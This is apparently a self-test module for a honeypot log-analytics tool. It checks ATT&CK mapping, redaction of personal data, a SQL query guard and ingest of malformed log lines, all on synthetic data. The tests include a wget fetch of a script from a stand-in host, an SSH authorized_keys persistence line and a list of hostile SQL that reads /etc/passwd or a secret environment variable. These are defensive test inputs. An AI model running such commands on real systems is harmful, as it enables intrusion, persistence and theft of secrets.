"""Environment checks and an end-to-end self-test on SYNTHETIC data (never touches real logs)."""
from __future__ import annotations

import importlib.util
import json
import re
import sys
import tempfile
import time
from pathlib import Path

from .config import dataset
from .etl import LOG_GLOB, SCHEMA, build_tables, iter_events
from .export import export_public
from .mitre_rules import analyze_command
from .store import check_sql
from .synthetic import generate_demo_logs

HOSTILE = ['[1, 2, 3]', '"just a string"', '{"session": {"x": 1}, "timestamp": "2026-01-01T00:00:00Z"}', "not json at all",
           '{"eventid": "cowrie.command.input", "session": "z", "timestamp": "2026-01-01T00:00:00Z", "input": 12345}']
PII = [{"eventid": "cowrie.login.failed", "session": "pii", "timestamp": "2026-01-01T00:00:00Z", "src_ip": "203.0.113.9", "username": "jane.doe@example.com", "password": "Hunter2!"},
       {"eventid": "cowrie.command.input", "session": "pii", "timestamp": "2026-01-01T00:00:01Z", "src_ip": "203.0.113.9", "input": "echo 'ops:S3cretPass99' | chpasswd"}]
BAD_SQL = ["DROP TABLE sessions", "SELECT 1; DROP TABLE sessions", "COPY sessions TO 'x.csv'", "SELECT * FROM read_csv('/etc/passwd')",
           "SELECT getenv('HONEYSCOPE_SALT')", "ATTACH 'x.db'", "SELECT * FROM 'file.parquet'"]


def doctor() -> list:
    def have(m):
        try:
            return importlib.util.find_spec(m) is not None
        except (ValueError, ImportError):  # half-initialised or unusual modules
            return False
    rows = [("Python 3.10 or newer", sys.version_info >= (3, 10), sys.version.split()[0])]
    rows += [(m, have(m), why) for m, why in [("duckdb", "storage and dashboard"), ("pyarrow", "parquet export"), ("streamlit", "dashboard"), ("plotly", "dashboard charts"),
                                               ("maxminddb", "offline GeoIP (optional)")]]
    for n in ("real", "demo"):
        d = dataset(n)
        rows += [(f"{n} raw logs", d.raw.exists(), str(d.raw)), (f"{n} database", d.db.exists(), str(d.db))]
    r = dataset("real")
    files = sorted(r.raw.glob(LOG_GLOB)) if r.raw.is_dir() else []
    age = f"{(time.time() - max(f.stat().st_mtime for f in files)) / 60:.0f} min" if files else ""
    rows.append(("real honeypot logs arriving", bool(files), f"{len(files)} file(s), newest written {age} ago" if files else "no cowrie.json yet: start the honeypot (docs/REAL_DATA.md)"))
    return [{"check": c, "ok": bool(o), "detail": d} for c, o, d in rows]


def selftest(n: int = 240, seed: int = 11) -> list:
    out = []

    def run(name, fn):
        try:
            ok, detail = fn()
        except Exception as e:  # a crashing check is a failing check
            ok, detail = False, f"{type(e).__name__}: {e}"
        out.append({"check": name, "ok": bool(ok), "detail": detail})

    with tempfile.TemporaryDirectory() as tmp:
        raw = Path(tmp) / "raw" / "cowrie.json"
        generate_demo_logs(raw, n, seed)
        events = list(iter_events(raw.parent))
        t = build_tables(events, key=b"selftest")
        s = t["sessions"]

        def campaigns():
            truth = {e["session"]: e["playbook"] for e in events if e.get("playbook") is not None}
            m = s.set_index("session_id")["campaign_cluster_id"]
            by_pb, by_cl = {}, {}
            for sid, pb in truth.items():
                by_pb.setdefault(pb, set()).add(m[sid])
                by_cl.setdefault(m[sid], set()).add(pb)
            ok = all(len(v) == 1 for v in by_pb.values()) and all(len(v) == 1 for v in by_cl.values())
            return ok, f"{len(by_pb)} planted playbooks -> {len(by_cl)} campaigns found, none merged or split"

        def labels():
            k, cmd, att, won = s["campaign_kind"], s["commands_count"] > 0, s["login_attempts"] > 0, s["login_success"]
            ok = ((k == "campaign") == cmd).all() and ((k == "idle_login") == (won & ~cmd)).all() and ((k == "brute_force") == (att & ~won & ~cmd)).all()
            return ok, f"{len(s)} sessions labelled"

        def attack():
            a, b = analyze_command("cd /tmp; wget http://x.test/a.sh"), analyze_command("echo this curl is only a word")
            ok = ("T1105" in a["mitre_techniques"] and "T1105" not in b["mitre_techniques"]
                  and "T1098.004" in analyze_command("cat k >> ~/.ssh/authorized_keys")["mitre_techniques"])
            return ok, "real commands map; look-alikes in echo do not"

        def export():
            blob = "".join(p.read_text() for p in export_public(build_tables(events + PII, key=b"selftest"), Path(tmp) / "pub", True))
            leaks = [x for x in ("jane.doe@example.com", "S3cretPass99", "Hunter2!", "password_hmac") if x in blob]
            leaks += ["an IP address"] if re.search(r"\b\d{1,3}(\.\d{1,3}){3}\b", blob) else []
            return not leaks, "no raw IPs, usernames, passwords or hashes" if not leaks else "LEAKED: " + ", ".join(leaks)

        def guard():
            blocked = 0
            for q in BAD_SQL:
                try:
                    check_sql(q)
                except ValueError:
                    blocked += 1
            return blocked == len(BAD_SQL) and bool(check_sql("SELECT COUNT(*) FROM sessions")), f"{blocked} of {len(BAD_SQL)} hostile queries blocked; plain SELECT allowed"

        def hostile():
            p = Path(tmp) / "bad" / "cowrie.json"
            p.parent.mkdir()
            p.write_text("\n".join(HOSTILE) + "\n" + "\n".join(json.dumps(e) for e in events[:5]) + "\n")
            return len(build_tables(iter_events(p.parent), key=b"selftest")["sessions"]) >= 1, f"{len(HOSTILE)} malformed lines skipped, valid lines kept"

        def oversize():
            t0 = time.time()
            analyze_command("a1" * 100000)
            return time.time() - t0 < 1.0, f"200 KB command analysed in {time.time() - t0:.2f}s"

        def isolation():
            r, d = dataset("real"), dataset("demo")
            return r.raw != d.raw and r.db != d.db, "demo and real data live in separate folders"

        run("Schema: every table has its documented columns", lambda: (all(list(t[k].columns) == [c for c, _ in v] for k, v in SCHEMA.items()), f"{len(SCHEMA)} tables"))
        run("Every synthetic connection became a session", lambda: (len(s) == n, f"{len(s)} of {n}"))
        run("Campaign recovery: planted playbooks are found", campaigns)
        run("Session labels are consistent with their activity", labels)
        run("Proxy (tunnel) attempts are recorded", lambda: (len(t["tunnels"]) > 0, f"{len(t['tunnels'])} tunnel requests captured"))
        run("ATT&CK mapping: real commands map, look-alikes do not", attack)
        run("Public export leaks nothing identifying", export)
        run("Query guard blocks writes, files, and secret lookups", guard)
        run("Hostile or malformed log lines do not break ingest", hostile)
        run("Oversized attacker input is handled in bounded time", oversize)
        run("Real and demo data are kept apart", isolation)
    return out
